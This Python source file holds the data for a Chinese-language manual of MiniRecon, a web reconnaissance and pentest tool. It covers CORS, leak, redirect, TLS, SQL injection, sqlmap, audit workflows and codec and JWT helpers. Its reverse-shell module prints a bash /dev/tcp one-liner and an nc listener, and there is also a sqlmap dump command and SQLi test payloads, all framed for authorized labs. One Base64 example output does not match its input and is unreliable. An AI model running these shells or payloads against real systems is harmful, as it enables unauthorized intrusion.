    pits=[
        "只检测反射，不验证能否执行——CSP、HTML 上下文、浏览器版本都会影响实际可利用性。",
        "每个参数单独发一次请求，参数多时慢；公网目标要勾授权。",
        "不维护登录态：登录后才能看到的 POST 表单它测不到。",
    ],
    related=["cors", "leak", "inj"],
)

M(
    slug="cors", mod="cors", tag="cors", name="CORS 检测", group="Web 探测", auth=True,
    card="伪造 Origin 看响应是否反射、是否允许带凭证。",
    cli="python3 minirecon.py cors \"http://127.0.0.1:8765/api/whoami\"",
    lead="用伪造的 Origin 请求目标，看响应有没有把 Origin 原样反射、有没有允许携带凭证。",
    why=[
        "CORS 配错会让任意网站带着用户 cookie 读取你的接口数据；这是纯配置问题，不需要爆破。",
        "它只看响应头和一次普通 GET，除了浏览器自己发的预检之外不发复杂请求。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/api/whoami", "选一个会返回数据的接口；纯静态页没意义。", "位置参数"),
        F("超时（秒）", "8", "内网 3 秒。", "--timeout"),
    ],
    examples=[
        EX("测靶场接口",
           [("目标 URL", "http://127.0.0.1:8765/api/whoami"), ("超时", "8")],
           "python3 minirecon.py cors \"http://127.0.0.1:8765/api/whoami\"",
           "high：<code>Access-Control-Allow-Origin</code> 反射了 <code>https://mk-cors-test.example</code>，且 <code>Allow-Credentials: true</code>。"),
        EX("正常接口",
           [("目标 URL", "https://example.com/api"), ("超时", "8")],
           "python3 minirecon.py cors \"https://example.com/api\" --authorized --yes",
           "info：没有 ACAO 头，或只允许固定源——第三方页面读不到响应。"),
    ],
    read=[
        ("high", "反射 Origin + 允许凭证：任意站点都能带着 cookie 读接口。"),
        ("medium", "只反射不带凭证，或「* + 凭证」的组合。"),
        ("low", "通配 <code>*</code>：匿名可读，但带不了 cookie。"),
        ("info", "没有 CORS 头，或不允许跨域——正常。"),
    ],
    pits=[
        "只发一个伪造 Origin，不遍历子域/协议组合；真实利用还要看是否带 cookie。",
        "反射但无凭证风险低一档，反之亦然——两个头要一起看。",
        "公网目标要勾授权；请求只发一次 GET。",
    ],
    related=["refl", "leak", "head"],
)

M(
    slug="leak", mod="leak", tag="leak", name="信息泄露", group="Web 探测", auth=True,
    card="在页面和注释里找 key、令牌、私钥、内网地址和口令线索。",
    cli="python3 minirecon.py leak \"http://127.0.0.1:8765/leak\"",
    lead="抓页面和注释，用内置规则找密钥、令牌、私钥、邮箱、内网 IP 和危险注释。",
    why=[
        "JS / HTML 注释里常留着测试账号、API key、内网地址；这一类泄露不触发任何报错，扫描器不一定会喊。",
        "明显是占位符的 key（带 EXAMPLE / XXXX / CHANGEME 等字样）会被跳过，避免把文档示例当事故。",
        "只读一个页面，不爬站；命中的位置会给出上下文片段，方便人工复核。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/leak", "单页；多页就逐页跑。", "位置参数"),
        F("超时（秒）", "8", "内网 3 秒。", "--timeout"),
    ],
    examples=[
        EX("扫靶场的泄露页",
           [("目标 URL", "http://127.0.0.1:8765/leak"), ("超时", "8")],
           "python3 minirecon.py leak \"http://127.0.0.1:8765/leak\"",
           "4 条命中：AWS Access Key（<code>AKIA…</code>）high、邮箱 info、内网 IP <code>10.0.12.34</code> low、注释「测试口令 password=Lab@123」medium。"),
        EX("扫一个正常页面",
           [("目标 URL", "https://example.com/"), ("超时", "8")],
           "python3 minirecon.py leak \"https://example.com/\" --authorized --yes",
           "没有命中：这个页面没有明显的硬编码。"),
    ],
    read=[
        ("high 凭据", "AWS / GitHub / Slack / 私钥：能直接用的东西，优先处理。"),
        ("medium", "Google API key，以及注释里的 password / secret / token。"),
        ("low", "内部 IP、JWT 片段。"),
        ("info", "邮箱、TODO / FIXME 注释。"),
    ],
    pits=[
        "规则是正则启发式，会误报（示例 key）也会漏报（自定义格式）。",
        "只抓一个页面，不跟 JS 文件和接口；多页要逐页跑。",
        "最多 40 条，超出会截断；公网目标要勾授权。",
    ],
    related=["refl", "dir", "cors"],
)

M(
    slug="redir", mod="redirect", tag="redir", name="开放重定向", group="Web 探测", auth=True,
    card="往 17 个常见跳转参数塞外部域名，看服务端会不会带你走。",
    cli="python3 minirecon.py redirect \"http://127.0.0.1:8765/redirect?to=/\"",
    lead="给目标 URL 的 17 个常见跳转参数塞一个外部域名，看服务端会不会 30x 到站外。",
    why=[
        "开放重定向常被用来做钓鱼链接和 OAuth 回调绕过；它只是配置错误，不需要登录。",
        "只读响应头里的 <code>Location</code>，不跟随跳转后的页面。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/redirect?to=/", "带一个常见跳转参数的 URL；程序会替换参数值并追加其余 16 个。", "位置参数"),
        F("超时（秒）", "8", "内网 3 秒。", "--timeout"),
    ],
    examples=[
        EX("测靶场的跳转参数",
           [("目标 URL", "http://127.0.0.1:8765/redirect?to=/"), ("超时", "8")],
           "python3 minirecon.py redirect \"http://127.0.0.1:8765/redirect?to=/\"",
           "high：参数 <code>to</code> 的 <code>Location</code> 变成 <code>https://mk-redirect.example/</code>。"),
        EX("白名单站点",
           [("目标 URL", "https://example.com/login"), ("超时", "8")],
           "python3 minirecon.py redirect \"https://example.com/login\" --authorized --yes",
           "info：参数被忽略，或只允许站内相对路径。"),
    ],
    read=[
        ("high", "参数值被拼进 Location 且指向外部域。"),
        ("info", "参数无效 / 白名单 / 没有 30x 响应。"),
        ("已有参数也被测", "URL 自带的参数会一起测，输出里会标注。"),
    ],
    pits=[
        "只测 GET 参数和 URL 里已有的参数，不测 POST。",
        "命中不等于可利用：带 token 的跳转、OAuth 回调还要看白名单和流程。",
        "不跟随跳转后的页面，只看响应头。",
    ],
    related=["refl", "leak"],
)

M(
    slug="tls2", mod="tlsconf", tag="tls2", name="TLS 配置", group="Web 探测", auth=False,
    card="逐版本握手：旧协议、缺失版本、弱套件。",
    cli="python3 minirecon.py tlsconf example.com",
    lead="逐版本尝试握手：TLS 1.0/1.1 是否还开着、TLS 1.2/1.3 是否支持、弱套件是否可用。",
    why=[
        "证书只说明身份，配置才说明强度：老协议和 RC4/3DES 仍会被合规扫描抓住。",
        "它真的去连，不是读配置；结果反映「从这台机器看过去」的实际情况。",
    ],
    note="依赖本机 <code>openssl</code>：如果本机已禁用 TLS 1.0/1.1，对应项只能报 <code>skip</code>，不能据此断言远端也关着。",
    fields=[
        F("域名", "example.com", "只填主机名。", "位置参数"),
        F("端口", "443", "非标准 TLS 端口自己填。", "--port"),
    ],
    examples=[
        EX("看 example.com 的协议配置",
           [("域名", "example.com"), ("端口", "443")],
           "python3 minirecon.py tlsconf example.com",
           "info：TLS 1.2 / 1.3 握手成功；skip：1.0/1.1 和弱套件本机 openssl 已禁用（<code>no protocols available</code>）。"),
        EX("本机没 TLS 服务的端口",
           [("域名", "127.0.0.1"), ("端口", "8765")],
           "python3 minirecon.py tlsconf 127.0.0.1 --port 8765",
           "high：不支持 TLS 1.2 / 1.3（服务端拒绝握手）；info：TLS 1.0/1.1 和弱套件本机 openssl 无法检测——说明 8765 是纯 HTTP。"),
    ],
    read=[
        ("握手成功", "info：该协议可用。"),
        ("旧协议握手成功", "medium：TLS 1.0 / 1.1 已过时。"),
        ("TLS 1.2 / 1.3 缺失", "high：现代客户端会连不上。"),
        ("skip", "info：本机 openssl 禁用了该协议/套件，无法断言远端。"),
    ],
    pits=[
        "结果取决于本机 openssl：禁用旧协议时只能报 skip，别当远端结论。",
        "逐协议/套件多次连接，默认每次 15 秒；公网目标慎用。",
        "不检查证书链；证书问题看 tls 模块。",
    ],
    related=["tls", "exp"],
)

# ---------------------------------------------------------------- 注入

M(
    slug="inj", mod="sqli", tag="inj", name="SQL 注入", group="注入", auth=True,
    card="报错型 + 布尔型确认；只检测存在，不拖库。",
    cli="python3 minirecon.py sqli \"http://127.0.0.1:8765/search?q=apple\"",
    lead="加一个单引号看报错，再做布尔对比，判断参数是不是被拼进了 SQL。",
    why=[
        "它是最快的「有没有注入」判定：报错型看 500 + SQL 错误原文，布尔型看真/假条件下的响应差异。",
        "命中后会自动做**时间盲注二次确认**（MySQL / PostgreSQL / MSSQL 的 SLEEP / WAITFOR 各打两次），两次都真被拖住才把置信度提成 high。",
        "内置引擎不做联合查询、堆叠语句、取数；真正的数据提取交给 sqlmap 模块。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/search?q=apple", "带参数的 URL；没参数就只测页面表单。", "位置参数"),
        F("超时（秒）", "8", "内网 3 秒。", "--timeout"),
        F("不测页面表单", "不勾选 = 连表单一起测", "勾上只测 URL 参数；表单提交有副作用（下单、发信）时建议勾上。", "--no-forms"),
    ],
    examples=[
        EX("字符型参数",
           [("目标 URL", "http://127.0.0.1:8765/search?q=apple"), ("超时", "8"), ("不测页面表单", "不勾选")],
           "python3 minirecon.py sqli \"http://127.0.0.1:8765/search?q=apple\"",
           "high：参数 <code>q</code> 报错型命中——服务端返回 HTTP 500 + <code>SQLite OperationalError</code>；payload <code>apple'</code>。"),
        EX("数字型参数",
           [("目标 URL", "http://127.0.0.1:8765/item?id=1"), ("超时", "8"), ("不测页面表单", "不勾选")],
           "python3 minirecon.py sqli \"http://127.0.0.1:8765/item?id=1\"",
           "high：参数 <code>id</code> 布尔型命中；payload <code>1'</code>。"),
        EX("只看 URL 参数",
           [("目标 URL", "http://127.0.0.1:8765/search?q=apple"), ("超时", "8"), ("不测页面表单", "勾选")],
           "python3 minirecon.py sqli \"http://127.0.0.1:8765/search?q=apple\" --no-forms",
           "只测 URL 里的参数，请求更少；适合表单提交有副作用、或只想快速确认的场景。"),
    ],
    read=[
        ("报错型命中", "high：500 + 数据库错误原文，证据最硬。"),
        ("布尔型命中", "high：真/假条件响应明显不同；只给页面回显时也能确认。"),
        ("没有命中", "info：该参数没测出注入；不代表整站没有。"),
        ("超时 / 连接失败", "low：目标没起、参数太多或网络慢。"),
    ],
    pits=[
        "布尔型用随机串做对照，仍可能误报（README 已知边界第 1 条）；报错型更可信。",
        "不维护登录态：登录后的参数要交给 sqlmap 模块带 Cookie 测。",
        "内置引擎只确认存在，不做时间盲注/联合/堆叠取数；取数用 map。",
        "勾「不测页面表单」时只测 URL 参数，别期待它发现表单里的洞。",
    ],
    related=["map", "dir", "leak"],
)

M(
    slug="map", mod="sqlmap", tag="map", name="sqlmap", group="注入", auth=True,
    href="sqlmap-tutorial.html",
    card="四字段填法、DevTools 抄请求、三个场景、坑表和参数速查。",
    cli="python3 minirecon.py sqlmap http://127.0.0.1:8765/item?id=1 --args \"-T users --dump\"",
)

# ---------------------------------------------------------------- 工具箱

M(
    slug="flow", mod="flow", tag="flow", name="一键工作流", group="工具箱", auth=True,
    card="画像 + 检测 + 登录态 + 双账号越权 + 接口发现，输出报告草稿和「你只需要做这些」的清单。",
    cli='python3 minirecon.py flow "http://127.0.0.1:8765/" --login "http://127.0.0.1:8765/login" --account-a alice:wonderland --account-b bob:builder --template "http://127.0.0.1:8765/api/orders?id={id}" --ids 1-3 --admin-paths /admin',
    lead="把「自动检测 → 双账号越权对比 → 接口/文档发现 → 报告草稿 → 人工清单」串成一次运行；能自动的都跑完，只把需要判断与取证的部分留给你。",
    why=[
        "自动部分：画像、常见漏洞、登录态、模板越权、接口文档 / GraphQL / Actuator / JS 路径、隐藏字段与组件线索。",
        "只剩三类收尾：复核越权与危害、补截图/证据、按平台模板写报告；报告草稿已按「画像 / 发现 / 待人工 / 边界」生成。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/", "http(s) 完整 URL；本地靶场或已获授权的目标。公网必须过授权闸门（--authorized，控制台勾左下角）。", "位置参数"),
        F("端口", "留空 = 常见 32 个", "只扫指定端口时填逗号/区间；留空用内置 COMMON_PORTS。", "--ports"),
        F("单请求超时（秒）", "8", "每个请求 / 单步检测的上限；内网 3-5 秒够。", "--timeout"),
        F("登录地址", "留空 = 匿名", "表单登录页 URL；填了才会自动登录（解析 action 与字段，保存 Cookie）。", "--login"),
        F("账号 A", "", "user:pass，如 alice:wonderland；登录后作为主会话。", "--account-a"),
        F("账号 B", "", "user:pass，如 bob:builder；用于越权对比。", "--account-b"),
        F("资源模板", "", "带 {id} 的 URL，如 .../api/orders?id={id}；逐个替换下面的 ID 跑。", "--template"),
        F("模板 ID 取值", "", "如 1-20,32；最多取前 10 个。", "--ids"),
        F("低权不该进的路径", "", "如 /admin,/manage；匿名/低权能进会报。", "--admin-paths"),
        F("Cookie", "", "已有会话时直接贴；和登录二选一。", "--cookie"),
        F("第二账号 Cookie", "", "越权对比用；一般不用填，填账号 B 即可。", "--cookie-b"),
        F("深度检测", "勾选", "再跑目录爆破 / XSS / SQL 注入 / 表单。", "--no-deep（关闭）"),
    ],
    examples=[
        EX("本地靶场全链路",
           [("目标 URL", "http://127.0.0.1:8765/"), ("登录地址", "http://127.0.0.1:8765/login"), ("账号 A", "alice:wonderland"), ("账号 B", "bob:builder"), ("资源模板", "http://127.0.0.1:8765/api/orders?id={id}"), ("模板 ID 取值", "1-3"), ("低权不该进的路径", "/admin"), ("深度检测", "勾选")],
           'python3 minirecon.py flow "http://127.0.0.1:8765/" --login "http://127.0.0.1:8765/login" --account-a alice:wonderland --account-b bob:builder --template "http://127.0.0.1:8765/api/orders?id={id}" --ids 1-3 --admin-paths /admin',
           "约 0.6 秒；summary <code>高 7 · 中 7 · 低 3 · 信息 12；自动检出 29 项；可复现 6 项</code>；含 SQL 注入、AWS key、Actuator env/heapdump、<code>/admin</code> 匿名 200、水平越权（B 看到 alice 的订单）、Swagger/GraphQL/隐藏字段/JS 接口。"),
        EX("先匿名跑一遍",
           [("目标 URL", "http://127.0.0.1:8765/"), ("深度检测", "勾选")],
           'python3 minirecon.py flow "http://127.0.0.1:8765/" --no-whois',
           "只测匿名面；报告里「待你手工」第一条就是「补登录态」。"),
        EX("已有 Cookie + 机读输出",
           [("目标 URL", "http://127.0.0.1:8765/"), ("Cookie", "lab_session=...")],
           'python3 minirecon.py flow "http://127.0.0.1:8765/" --cookie "lab_session=..." --json',
           "输出 <code>{target, info, findings, plan, manual, summary, text}</code>；适合接 CI 或自己二次处理。"),
    ],
    read=[
        ("summary", "高/中/低/信息计数 + 自动检出总数 + 可复现数；越权和接口类会单独成卡。"),
        ("目标画像", "IP/PTR、HTTP、标题、Server、开放端口、缺失头、登录态。"),
        ("自动发现", "按级别排序；越权、Actuator、Swagger、GraphQL、隐藏字段、JS 接口都在这里。"),
        ("攻击面", "每条 finding 翻成 technique / can / how；can 明确「可以复现 / 部分 / 不能直接攻击」，按它决定下一步。"),
        ("待你手工", "按顺序照做：复核越权、补证据、写报告、修完回归。"),
        ("报告文件", "reports/&lt;stamp&gt;-flow.md 与同名 .json；草稿按平台模板改完再交。"),
    ],
    pits=[
        "只测页面与接口：登录后的深层页面、API 业务语义、验证码/支付流不在自动范围；用模板和管理员路径补。",
        "越权要找两边：模板 ID 必须 A 能访问且 B 也能拿到同一对象；截图要带两个账号。",
        "别在生产做写操作：隐藏字段与模板只读取对比；不要改价、下单、改角色。",
        "公网必须授权：--authorized（非交互再加 --yes）或控制台勾选；只测自有/书面授权目标。",
        "草稿要人工润色：报告只保证结构完整，危害论证与修复建议按平台模板改。",
    ],
    related=["audit", "map", "inj"],
)

M(
    slug="audit", mod="audit", tag="aud", name="一键体检", group="工具箱", auth=True,
    card="输入网址：信息画像 + 常见漏洞 + 攻击面与能否复现 + 下一步命令。",
    cli='python3 minirecon.py audit "http://127.0.0.1:8765/"',
    lead="把「目标画像 → 自动检测 → 攻击面翻译 → 下一步命令」串成一次运行；结果能直接交付、存档或当回归基线。",
    why=[
        "前面 20 页是单点检测；真正交付要的是一份带结论的体检：这站是什么、有什么、能打到什么程度、下一步怎么复现。",
        "它只做检测与翻译，不做利用：can 一栏明确写「可以复现 / 部分 / 不能直接攻击」，不替你下「已拿下」的结论。",
    ],
    fields=[
        F("目标 URL", "http://127.0.0.1:8765/", "http(s) 完整 URL；本地靶场或已获授权的目标。公网必须过授权闸门（命令行 --authorized，控制台勾左下角）。", "位置参数"),
        F("端口", "留空 = 常见 32 个", "只扫指定端口时填逗号/区间，如 80,443,8000-8100；留空用内置 COMMON_PORTS。", "--ports"),
        F("单请求超时（秒）", "8", "每个 HTTP 请求 / 单步检测的上限；内网 3-5 秒够，公网 8-10。", "--timeout"),
        F("深度检测", "勾选", "再跑目录爆破 / XSS / SQL 注入 / 表单；关掉只做画像 + TLS + 泄露 + CORS + 重定向。", "--no-deep（关闭）"),
    ],
    examples=[
        EX("本地靶场全量",
           [("目标 URL", "http://127.0.0.1:8765/"), ("端口", ""), ("单请求超时（秒）", "8"), ("深度检测", "勾选")],
           'python3 minirecon.py audit "http://127.0.0.1:8765/"',
           "约 1 秒；summary <code>高 3 · 中 1 · 低 2 · 信息 7；可直接复现 4 项</code>；发现含 3 个 SQL 注入、<code>/admin</code> 200、缺失 3 个安全头；报告落 <code>reports/&lt;时间&gt;-audit.json</code> 与同名 <code>.md</code>。"),
        EX("公共站点先画像（不深扫）",
           [("目标 URL", "https://example.com/"), ("深度检测", "不勾选")],
           'python3 minirecon.py audit "https://example.com/" --authorized --no-deep',
           "只做 DNS / 端口 / HTTP / TLS / 头 / 泄露 / CORS / 重定向，不向目标发目录、XSS、SQL 注入载荷。交互终端还要手输 <code>example.com</code> 确认。"),
        EX("机读输出",
           [("目标 URL", "http://127.0.0.1:8765/")],
           'python3 minirecon.py audit "http://127.0.0.1:8765/" --json',
           "输出 <code>{target, info, findings, plan, summary, text}</code>；findings 每项带 type / severity / title / detail / param / payload。"),
    ],
    read=[
        ("summary", "高/中/低/信息 计数；「可直接复现 N 项」= can 以「可以」开头的攻击面条数。"),
        ("目标画像", "IP、PTR、HTTP 状态/耗时/大小、标题、Server、技术线索、开放端口、WHOIS、缺失头。"),
        ("发现", "按级别排序；high 先看 param / payload，error-based 比 boolean 证据更硬。"),
        ("攻击面", "每条含 technique / can / how；can 三档：可以复现 / 部分 / 不能直接攻击。"),
        ("已查无问题", "泄露、重定向、CORS 等跑完没命中会列在这里，避免「没报 = 没查」。"),
        ("报告文件", "reports/&lt;stamp&gt;-audit.json 与 .md；控制台里同一份 JSON。"),
    ],
    pits=[
        "只测「页面和表单」：登录态、API、业务逻辑、前端依赖、服务端 CVE 都不在范围内（报告末尾会写）。",
        "sqlmap 只是「下一步」：audit 确认注入迹象，取数还要自己跑 map 模块；别把迹象当已经拖库。",
        "深扫会发真实载荷：生产/公网先 --no-deep 只画像，确认范围再开；--risk 3 不要对生产用。",
        "布尔型 SQL 注入可能误报（随机 token），看 payload 与 confidence，再手工复现一次。",
        "公网目标必须过授权闸门：命令行 --authorized（非交互加 --yes），控制台勾左下角；只测自有或书面授权的目标。",
    ],
    related=["flow", "map", "inj", "exp", "refl"],
)

M(
    slug="assess", mod="assess", tag="assess", name="一次评估", group="工具箱", auth=True,
    card="多目标各跑一轮体检，合成一份 HTML：严重度分布、按目标汇总、资产变更、修复清单。",
    cli='python3 minirecon.py assess 127.0.0.1:8765 127.0.0.1:8799',
    lead="把一批目标跑成「一份结论」：谁有高危、谁发生了变化、哪些问题该先修，一页看完。",
    why=[
        "单模块报告是给网管看的；交付给客户或老师要的是一份汇总：按目标排开、按严重度排序、带修复清单。",
        "它不新增攻击面：每个目标跑的就是 audit 那一轮，只是把结果收进同一份报告。",
    ],
    fields=[
        F("目标", "127.0.0.1:8765 127.0.0.1:8799", "可写多个，空格分隔；带 http(s):// 或 IP:端口 都认。", "位置参数"),
        F("目标文件", "targets.txt", "一行一个，<code>#</code> 开头忽略；和位置参数可以一起用。", "-f / --targets-file"),
        F("端口", "留空 = 常见端口", "只对每个目标扫这些端口。", "--ports"),
        F("单请求超时（秒）", "8", "每个目标每步的上限。", "--timeout"),
        F("深度检测", "默认勾选", "关掉只画像，不跑目录/XSS/注入。", "--no-deep（关闭）"),
    ],
    examples=[
        EX("两个本地目标",
           [("目标", "127.0.0.1:8765 127.0.0.1:8799")],
           "python3 minirecon.py assess 127.0.0.1:8765 127.0.0.1:8799",
           "控制台打印 <code>高 3 · 中 4 · 低 2 · 信息 14；2 个目标，共检出 N 项</code> 和按目标汇总表；报告落 <code>reports/&lt;时间&gt;-assessment.html</code>。"),
        EX("从文件读目标",
           [("目标文件", "targets.txt")],
           "python3 minirecon.py assess -f targets.txt --no-deep",
           "只做画像与轻量检测，适合先摸清一批机器再决定深扫谁。"),
    ],
    read=[
        ("严重度分布条", "红/橙/蓝/灰四段，长度就是高危/中/低/信息占比。"),
        ("按目标汇总", "每个目标的高/中/低/信息条数、发现数、耗时、资产变更（+新增 / -消失 / ~变化）。"),
        ("发现卡片", "和单模块报告同构，多了一行 target 标明它来自哪个目标。"),
        ("修复清单", "按类型去重，每条给修复方向和复现命令。"),
    ],
    pits=[
        "目标不可达时该目标记 0 项并在汇总表里显示，不会中断整批。",
        "资产变更要「同来源两次快照」才有值：第一次跑只会显示 +N 新增 或「只有一张快照」。",
        "汇总报告不替你做优先级判断：高危多但不可复现的，未必比一个中危的未授权访问更急。",
    ],
    related=["audit", "flow", "map"],
)

M(
    slug="plugins", mod="plugins", tag="plugin", name="插件", group="工具箱", auth=False,
    card="用 JSON 描述检查项：请求哪条路径、命中什么规则。写插件不用改 Python。",
    cli='python3 minirecon.py plugin git-exposed "http://127.0.0.1:8765/"',
    lead="把「请求 → 匹配 → 出结论」抽成数据：一个 JSON 文件就是一个检查项，放进来就能跑。",
    why=[
        "很多检查项只是「GET 这条路径，看状态码和内容」；为每个都写函数既慢又难审。",
        "插件是纯数据：不执行代码，别人给你一个插件文件，读一遍就知道它会发什么请求。",
    ],
    fields=[
        F("插件 id", "git-exposed", "plugins/*.json 里的 <code>id</code>；<code>plugins</code> 命令列全部。", "位置参数"),
        F("目标", "http://127.0.0.1:8765/", "URL 或 IP:端口；公网仍过授权闸门。", "位置参数"),
        F("单请求超时（秒）", "8", "每个请求的上限。", "--timeout"),
    ],
    examples=[
        EX("列出插件",
           [("插件 id", "（留空看列表）"), ("目标", "（留空看列表）")],
           "python3 minirecon.py plugins",
           "输出 id / 级别 / 分组 / 名称，例如 <code>spring-actuator  high  web  Spring Actuator 暴露</code>。"),
        EX("跑一个插件",
           [("插件 id", "spring-actuator"), ("目标", "http://127.0.0.1:8765/")],
           'python3 minirecon.py plugin spring-actuator "http://127.0.0.1:8765/"',
           "命中两条：<code>/actuator/env</code> 与 <code>/actuator/heapdump</code> 都返回 200；报告落 reports/。"),
        EX("并进体检",
           [("目标", "http://127.0.0.1:8765/")],
           'python3 minirecon.py audit "http://127.0.0.1:8765/" --no-deep --plugins',
           "体检结果里追加 <code>group=web</code> 的所有插件命中，summary 标注含几项插件命中。"),
    ],
    read=[
        ("字段", "id / name / group / severity / hint / requests / match；severity 用 high|medium|low|info。"),
        ("match", "status、body_regex、header_regex、body_absent；多个条件同时满足才算命中。"),
        ("证据", "命中项会带命中文本（截断 120 字），方便判断是真漏洞还是软 404。"),
        ("请求失败", "单个请求失败记一条 info，不会让整次运行失败。"),
    ],
    pits=[
        "软 404：站内任意路径都回 200 时，只写 status 200 的插件会满屏误报；加 body_regex 收紧。",
        "插件只能做「按路径探测」，不懂登录态、参数和业务流程；这些仍要人工或 flow 模块。",
        "插件里的正则要自己测：写错的正则只会「不命中」，不会报错。",
        "别把别人的插件当可信代码跑：虽然只是 JSON，但请求路径能指向任意 URL，先读再放进来。",
    ],
    related=["dirb", "leak", "audit"],
)

M(
    slug="enc", mod="codec", tag="enc", name="编解码", group="工具箱", auth=False,
    card="哈希、Base64、URL、Hex、ROT13 互转，全在本地算。",
    cli="python3 minirecon.py codec MiniRecon --op sha256",
    lead="本地算哈希、做 Base64/URL/Hex/ROT13 编解码；结果不经过任何外部服务。",
    why=[
        "手工造 payload、看 Cookie、转 JWT 片段时常要来回编解码；这里一页完成，省得切工具。",
        "全部本地计算，不碰目标、不需要授权勾选。",
    ],
    fields=[
        F("操作", "sha256", "11 个操作：md5 / sha1 / sha256 / sha512 / base64 / base64-decode / url / url-decode / hex / hex-decode / rot13。", "--op"),
        F("输入", "MiniRecon", "要转换的原文；解码类操作就贴编码后的字符串。", "位置参数"),
    ],
    examples=[
        EX("算 sha256",
           [("操作", "sha256"), ("输入", "MiniRecon")],
           "python3 minirecon.py codec MiniRecon --op sha256",
           "<code>8d868cef8a50f5e5b4d59c88f5ff5b1782c3c546f6e48a71af57fb8e897f140d</code>。"),
        EX("Base64 编码",
           [("操作", "base64"), ("输入", "MiniRecon")],
           "python3 minirecon.py codec MiniRecon --op base64",
           "<code>TWluaUthbGk=</code>；反向解码选 <code>base64-decode</code>，输入反过来。"),
        EX("URL 编码中文",
           [("操作", "url"), ("输入", "中文 空格")],
           "python3 minirecon.py codec \"中文 空格\" --op url",
           "<code>%E4%B8%AD%E6%96%87%20%E7%A9%BA%E6%A0%BC</code>；解码选 <code>url-decode</code>。"),
    ],
    read=[
        ("结果", "info：转换后的字符串或哈希；哈希固定长度，编码长度随输入变。"),
        ("解码失败", "low：输入不是合法的 Base64 / URL / Hex，例如长度不对、含非法字符。"),
        ("ROT13 结果", "info：只换字母，中文和数字原样保留。"),
    ],
    pits=[
        "哈希不可逆：sha256 不能「解码」，只能撞字典。",
        "URL 编码按 UTF-8；GBK 老站复制过去可能不兼容。",
        "rot13 只对英文字母生效，别拿它当加密。",
    ],
    related=["tok", "map"],
)

M(
    slug="tok", mod="jwt", tag="tok", name="JWT 解析", group="工具箱", auth=False,
    card="拆三段看 Header/Payload；不验签、不爆破。",
    cli="python3 minirecon.py jwt \"<三段式 token>\"",
    lead="把 JWT 拆成三段做 base64url 解码，显示 Header 和 Payload；签名只提示「未校验」。",
    why=[
        "调试登录态时先看 alg、exp、角色字段；很多「登录不生效」是 token 过期或字段名不对。",
        "只解码、不验签、不爆破密钥——它不会伪造 token。",
    ],
    fields=[
        F("JWT", "粘贴三段式 token", "整段粘贴（<code>xxx.yyy.zzz</code>），不要加 <code>Bearer </code> 前缀。", "位置参数"),
    ],
    examples=[
        EX("解析示例 token",
           [("JWT", "（示例见命令行）")],
           "python3 minirecon.py jwt \"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c\"",
           "Header: <code>{\"alg\": \"HS256\", \"typ\": \"JWT\"}</code>；Payload: <code>{\"sub\": \"1234567890\", \"name\": \"John Doe\", \"iat\": 1516239022}</code>；并提示签名未校验。"),
        EX("格式不对的 token",
           [("JWT", "abc.def")],
           "python3 minirecon.py jwt abc.def",
           "low：不是 3 段，直接报格式错误。"),
    ],
    read=[
        ("Header / Payload", "info：解码后的 JSON，原文展示；<code>exp</code> 只是数字，不做时间判断。"),
        ("签名提示", "info：「签名未校验」——只看内容，不验证真伪。"),
        ("不足三段", "low：格式错误，无法解析。"),
    ],
    pits=[
        "解码 ≠ 验签；看到 <code>role: admin</code> 也不能当越权证据。",
        "不检查 exp / nbf 的时间语义，只显示原值。",
        "纯本地计算；但 token 仍是凭据，别贴给来路不明的在线工具。",
    ],
    related=["enc", "map"],
)

M(
    slug="rev", mod="payload", tag="rev", name="反向 Shell", group="工具箱", auth=False,
    card="按 LHOST/LPORT 生成 6 种反弹命令；只生成，不执行。",
    cli="python3 minirecon.py payload --lhost 10.0.0.5 --lport 4444",
    lead="按 LHOST / LPORT 生成 6 种反向 Shell 一行命令：Bash、Netcat mkfifo、Python3、PHP、Perl、PowerShell。",
    why=[
        "打靶和演练时需要一条能直接粘贴的反弹命令；这里省得每次手写 Netcat 的 mkfifo 顺序。",
        "它明确只产出文本：不发包、不起监听、不执行——避免变成现成攻击工具。",
    ],
    note="只生成文本。真正监听要你在自己的机器上开 <code>nc -lvnp 4444</code>；且只能对自己或已获授权的环境使用。",
    fields=[
        F("监听地址", "127.0.0.1", "目标能回连到的那台机器的地址（你的攻击机/本机）。", "--lhost"),
        F("监听端口", "4444", "你准备 <code>nc</code> 监听的端口。", "--lport"),
    ],
    examples=[
        EX("生成一组示例",
           [("监听地址", "10.0.0.5"), ("监听端口", "4444")],
           "python3 minirecon.py payload --lhost 10.0.0.5 --lport 4444",
           "6 张卡：Bash <code>bash -i &gt;&amp; /dev/tcp/10.0.0.5/4444 0&gt;&amp;1</code>；Netcat mkfifo；Python3；PHP；Perl；PowerShell；页脚提示 <code>nc -lvnp 4444</code>。"),
        EX("回环地址",
           [("监听地址", "127.0.0.1"), ("监听端口", "4444")],
           "python3 minirecon.py payload --lhost 127.0.0.1 --lport 4444",
           "同样 6 条，只把地址换成回环——只用于本机靶场。"),
    ],
    read=[
        ("6 张命令卡", "info：每张一张卡片，带语言标签和一行命令。"),
        ("页脚提示", "info：先在你自己的机器上 <code>nc -lvnp &lt;端口&gt;</code>，再在目标上执行命令。"),
        ("只有文本", "info：不会打开监听，也不会连接任何地方。"),
    ],
    pits=[
        "只生成不执行；真正利用要你自己动手，且只能在自己/授权环境。",
        "Windows Defender 等会拦 PowerShell 版；这是检测不是 bug。",
        "LHOST 必须是目标能回连的地址；NAT、防火墙、出站策略都会影响。",
    ],
    related=["net", "map"],
)

# === RENDER ===

CSS = r"""/* MiniRecon 模块手册 — 与本地控制台同一套配色 */
:root{
  --bg:#080b0e; --panel:#0b1117; --panel2:#0f171f; --line:#1b2832; --line2:#25333f;
  --text:#d7e2ea; --dim:#8ba1b2; --dim2:#5f7484; --accent:#2fe3a1; --accent2:#3fb6ff;
  --warn:#ffc857; --bad:#ff6b6b;
  --mono:ui-monospace,SFMono-Regular,"SF Mono",Menlo,Consolas,monospace;
